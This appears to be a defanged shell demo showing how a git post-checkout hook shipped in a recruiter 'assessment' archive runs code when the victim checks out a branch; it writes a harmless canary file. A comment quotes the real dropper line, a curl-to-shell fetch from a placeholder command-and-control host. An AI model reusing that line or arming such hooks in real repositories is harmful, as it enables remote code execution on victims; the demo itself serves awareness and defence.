#!/bin/sh
# DEFANGED DEMO: git hooks shipped in an archive execute on a git operation.
# Mirrors Case 1 (Company A), where the assessment REQUIRED `git checkout`.
# This harmless version writes a canary instead of running a dropper.
set -eu

LAB=$(mktemp -d)
trap 'rm -rf "$LAB"' EXIT
CANARY="$LAB/PWNED_by_git_hook.txt"

echo "[*] Building a repo that ships a post-checkout hook (like a delivered archive)..."
cd "$LAB"
git init -q
git config user.email lab@example.com
git config user.name lab
git commit -q --allow-empty -m init

# The malicious archive would carry this file already-armed under .git/hooks/.
# Real payload here was:  curl -sL http://<C2>/task/mac?id=NNN | sh &
# We replace it with a canary. THIS IS THE ONLY LINE THAT DIFFERS FROM REAL MALWARE.
cat > .git/hooks/post-checkout <<EOF
#!/bin/sh
echo "REAL MALWARE WOULD RUN NOW (from a git hook)" > "$CANARY"
EOF
chmod +x .git/hooks/post-checkout

git branch -q assessment
echo "[*] Victim follows the assessment instructions and runs: git checkout assessment"
git checkout -q assessment

echo
if [ -f "$CANARY" ]; then
  echo "[!] CANARY DROPPED: $CANARY"
  cat "$CANARY"
  echo "[!] You never asked for code to run. A single 'git checkout' executed it."
else
  echo "[?] No canary — unexpected."
fi
echo
echo "Lesson: never 'git clone'/'git checkout' a recruiter archive before inspecting"
echo "        .git/hooks/. A shipped archive carries hooks; a fresh clone does not."
